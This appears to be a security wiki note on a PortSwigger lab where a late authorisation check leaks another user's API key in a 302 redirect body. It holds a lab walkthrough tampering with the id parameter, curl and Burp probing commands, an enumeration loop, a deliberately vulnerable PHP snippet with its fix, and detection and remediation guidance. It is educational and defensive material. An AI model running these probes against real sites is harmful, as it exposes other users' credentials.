# User ID controlled by request parameter with data leakage in redirect

The authorisation check exists and it fires — it just fires too late. The application has already loaded the victim's record and written it into the response body before deciding to redirect, so the data ships with the `302` that was supposed to prevent it.

> [!warning] Authorised use only
> The response you are reading contains another user's secret — in this lab an API key, in production frequently a token that grants access to their account. Retrieve it only against accounts you created, and treat any key recovered during a real engagement as a credential requiring disclosure and rotation.

---

## Overview

This variant is the most instructive in the family, because the application is *not* missing a check. Someone wrote the authorisation logic. It sits in the wrong place relative to the data access, and that single ordering error is enough.

```text
VULNERABLE ORDER                     CORRECT ORDER
1. read ?id=                         1. read ?id=
2. load the record                   2. AUTHORISE  ────► deny, return, done
3. render it into the response       3. load the record
4. AUTHORISE ──► set 302             4. render it
```

At step 4 in the vulnerable order the body already exists. Setting a redirect status and a `Location` header does not unwrite it. The browser dutifully navigates away without displaying the page, which is exactly why this survives manual testing — the tester sees a login screen and records a pass.

Classification: horizontal escalation via [CWE-639](https://cwe.mitre.org/data/definitions/639.html), compounded by [CWE-201](https://cwe.mitre.org/data/definitions/201.html) *Insertion of Sensitive Information Into Sent Data*. The late-check pattern itself is [CWE-696](https://cwe.mitre.org/data/definitions/696.html), *Incorrect Behavior Order*.

---

## How It Works

### A redirect is a suggestion, not a control

`302` is a status code, and the response carrying it is a complete HTTP message with a body the client is free to read:

```http
HTTP/1.1 302 Found
Location: /login
Content-Type: text/html
Content-Length: 3891

<!-- the victim's account page, in full -->
Your API Key is: REDACTED
```

Browsers hide this by following the `Location` and discarding the body. `curl` without `-L`, Burp Repeater, and any HTTP library with redirect-following disabled show it immediately. The security of the mechanism depends entirely on the client choosing not to look.

### How the ordering error gets written

It is usually a framework idiom applied in the wrong sequence. A controller loads data into the view context, and the guard is implemented as a filter that runs late, or as a check inside the template, or as an `after` hook:

```php
// VULNERABLE — the record is loaded and rendered before the guard runs.
$user = User::find($_GET['id']);
echo render('account', ['user' => $user]);      // body written
if ($user->id !== $_SESSION['user_id']) {
    header('Location: /login', true, 302);       // too late
}

// CORRECT — authorise, then return immediately. Nothing is rendered on the deny path.
if ($_GET['id'] !== $_SESSION['user_id']) {
    header('Location: /login', true, 302);
    exit;                                        // the exit is the fix
}
echo render('account', ['user' => User::find($_SESSION['user_id'])]);
```

The missing `exit`/`return` is the entire bug in a large share of real cases: the guard runs, sets the header, and then execution falls through into the rendering it was supposed to prevent.

### Where else the same error appears

- **`403` pages that embed the resource** they are refusing, for a "you don't have access to *Q4 Financials*" message that includes the document body.
- **SPA responses** returning `{"error":"forbidden","data":{...}}` where the front end renders only `error`.
- **Server-side includes and edge templating**, where a fragment is assembled before the authorisation decision reaches it.
- **Error pages in verbose mode** that dump the request context, including the loaded model.

---

## Finding It

**1. Stop following redirects.** This is the whole technique, and it is one flag.

```bash
# -L is ABSENT on purpose, and -D - prints the headers alongside the body.
curl -sS -D - -H "Cookie: session=$SESSION_B" \
  'https://target.example.com/my-account?id=target'
```

**2. Read the body of every non-`200` response.** `302`, `401`, `403`, `404` and `500` all carry bodies, and all of them are places where a late check leaves data behind.

**3. Compare `Content-Length` against expectation.** A denial should be small. A `302` with a four-kilobyte body has rendered something, and whatever it rendered is worth reading.

```bash
for id in mine target; do
  printf '%-8s ' "$id"
  curl -sS -o /dev/null -w '%{http_code} len=%{size_download}\n' \
    -H "Cookie: session=$SESSION_B" \
    "https://target.example.com/my-account?id=$id"
done
# 302 with len≈0     → genuine denial
# 302 with len≫0     → finding
```

**4. In Burp, turn off *Follow redirections* in Repeater** and read the raw response. Burp's **Comparer** against a legitimate denial makes the leaked block obvious.

**5. Grep the body for secrets** regardless of status — `api[-_]?key`, `token`, `secret`, `password`, `ssn`, `iban`.

> [!tip] Why this variant is missed
> Manual browser testing scores it as secure, because the browser does the attacker's job of hiding the evidence. Any methodology that judges access control by "what did the page show me" will pass this lab. Judge by what the *response* contained.

---

## Exploitation

### Lab walkthrough — PortSwigger `user-id-controlled-by-request-parameter-with-data-leakage-in-redirect`

**Credentials:** `wiener:peter` — **Goal:** submit Carlos's API key.

1. Log in as `wiener`, open **My account**, and send the request to Repeater:

   ```http
   GET /my-account?id=wiener HTTP/1.1
   Host: target-lab.web-security-academy.net
   Cookie: session=REDACTED
   ```

2. Change the identifier to `carlos` and send:

   ```http
   GET /my-account?id=carlos HTTP/1.1
   Host: target-lab.web-security-academy.net
   Cookie: session=REDACTED
   ```

3. The response is a `302 Found` pointing at `/login` — but the body is Carlos's account page:

   ```http
   HTTP/1.1 302 Found
   Location: /login

   Your API Key is: REDACTED
   ```

4. Copy the API key from the body and submit it with **Submit solution**.

Lab: <https://portswigger.net/web-security/access-control/lab-user-id-controlled-by-request-parameter-with-data-leakage-in-redirect>

If you attempt step 2 in the address bar, the browser follows the redirect and you see the login page. The lab is unsolvable that way, which is the point it is teaching.

---

## Impact

- **Disclosure of the victim's API key**, which is a durable credential — it survives password changes and session invalidation, and typically carries the user's full authority over the API.
- **Silent exploitation.** The attacker's traffic looks like a series of denials, and the application believes access was refused.
- **Whole-table exposure** where the identifier is enumerable, since the "denial" costs the attacker nothing.
- **A defect class rather than one route.** A late-check pattern is usually structural — the same filter ordering or missing `return` is likely present across the controller layer, so one finding warrants an audit of every guarded route.

---

## Detection

Uniquely in this family, the application *does* record a denial — which makes its own logs misleading. A SIEM rule counting `403`/`302` denials will conclude the control worked.

- **Response size on denial paths — the highest-value rule here.** Denials are small and uniform. Alert on any `302`, `401` or `403` whose `Content-Length` exceeds a small threshold for the route. This catches the class directly and needs no application changes beyond logging the size, which most access-log formats already do.
- **Denial-with-body, correlated to identifier tampering.** A session receiving many large-bodied denials across different `id` values is enumerating successfully. The volume of *denials* is the signal precisely because the attacker never needs a `200`.
- **Egress content inspection on non-`200` responses.** Where a DLP or response-inspection capability exists, point it at redirects and error responses specifically — they are the paths nobody thinks to inspect.
- **API-key use from a new context.** Downstream, the leaked key is used by a party that never authenticated as its owner. Bind keys to expected client characteristics and alert on divergence.

> [!note]
> **Instrumentation to add.** Log `status`, `bytes_sent` and the resolved `resource.owner` together. Without `bytes_sent` on denial paths, none of the above works — and it is the one field that makes this class visible without touching application code.

---

## Remediation

### 1. Authorise before you load, and return immediately

The check runs before the record is fetched, and the deny path terminates the request. In most frameworks this means a middleware or route guard, not an in-controller `if`, so it cannot be fallen through:

```php
if (!$policy->allows($session->user, 'account.read', $requestedId)) {
    return redirect('/login');   // returns — nothing after this runs
}
```

Audit for the missing-`exit` shape specifically; it is the most common instance and it is greppable.

### 2. Guarantee an empty body on every denial

Make the denial response a single object with no model attached — a shared handler that emits status, `Location` and nothing else. Where the framework permits, assert `Content-Length: 0` on redirect responses in tests.

### 3. Do not compute what you may not return

Ordering is a property of the code path, so remove the temptation: resolve authorisation as part of retrieval, using the scoped query from [[User-ID-controlled-by-request-parameter]]. If the record is never loaded, it cannot be rendered early.

### 4. Treat API keys as credentials

Store them hashed, show them once at creation, scope them narrowly, and support rotation. A leaked key should be revocable without disturbing the user's password or sessions.

### 5. Test the deny path's body, not just its status

```text
assert response.status in (302, 403)
assert len(response.body) == 0        # ← the assertion that catches this class
```

Most test suites assert only the status code, which is exactly why this ships.

---

## References

- [PortSwigger Web Security Academy — User ID controlled by request parameter with data leakage in redirect](https://portswigger.net/web-security/access-control/lab-user-id-controlled-by-request-parameter-with-data-leakage-in-redirect)
- [RFC 9110 §15.4 — Redirection 3xx status codes](https://www.rfc-editor.org/rfc/rfc9110.html#name-redirection-3xx)
- [OWASP WSTG — 4.5.2 Testing for Bypassing Authorization Schema (WSTG-ATHZ-02)](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/02-Testing_for_Bypassing_Authorization_Schema)
- [CWE-639 — Authorization Bypass Through User-Controlled Key](https://cwe.mitre.org/data/definitions/639.html)
- [CWE-201 — Insertion of Sensitive Information Into Sent Data](https://cwe.mitre.org/data/definitions/201.html)
- [CWE-696 — Incorrect Behavior Order](https://cwe.mitre.org/data/definitions/696.html)

---

## Related

- [[User-ID-controlled-by-request-parameter]] — the base flaw; this variant adds the ordering error.
- [[User-ID-controlled-by-request-parameter-with-password-disclosure]] — sibling variant leaking a password instead of a key.
- [[User-ID-controlled-by-request-parameter-with-unpredictable-user-IDs]] — sibling variant where the identifier must be harvested.
- [[Insecure-Direct-Object-References(IDOR)]] — the class.
- [[Unvalidated-Redirects]] — the redirect mechanism this abuses, and its other failure modes.
- [[Access-Control-Vulnerabilities-in-Web-Applications]] — the parent model.
- [[Source-Code-Review-Methodology]] — finding guards that set a header without returning.
